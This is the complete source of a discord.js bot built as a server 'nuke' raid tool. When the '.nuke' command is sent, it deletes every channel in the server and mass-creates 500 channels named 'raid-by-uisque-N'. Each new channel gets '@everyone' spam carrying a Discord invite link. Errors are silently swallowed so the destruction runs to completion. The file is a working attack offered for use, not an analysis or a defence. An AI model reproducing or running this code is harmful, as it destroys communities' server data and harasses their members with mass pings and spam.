const { Client, GatewayIntentBits, Options, ChannelType } = require("discord.js");

const client = new Client({
  intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent],
  makeCache: Options.cacheWithLimits({ MessageManager: 0, GuildMemberManager: 0 })
});

client.once("ready", () => console.log("Bot Turbo Online!"));

client.on("messageCreate", async (message) => {
  if (message.author.bot || message.content !== ".nuke") return;
  const guild = message.guild;
  const channels = await guild.channels.fetch();
  await Promise.all(channels.map(c => c.delete().catch(() => {})));
  for (let i = 0; i < 500; i += 10) {
    const batch = [];
    for (let j = 0; j < 10; j++) {
      if (i+j >= 500) break;
      batch.push(guild.channels.create({ name: `raid-by-uisque-${i+j+1}`, type: ChannelType.GuildText })
        .then(c => {
          for(let k=0; k<5; k++) c.send("@everyone raid by uisque https://discord.gg/QEP9mWBud").catch(() => {});
        }).catch(() => {}));
    }
    await Promise.all(batch);
    await new Promise(r => setTimeout(r, 150));
  }
});

client.login(process.env.TOKEN);
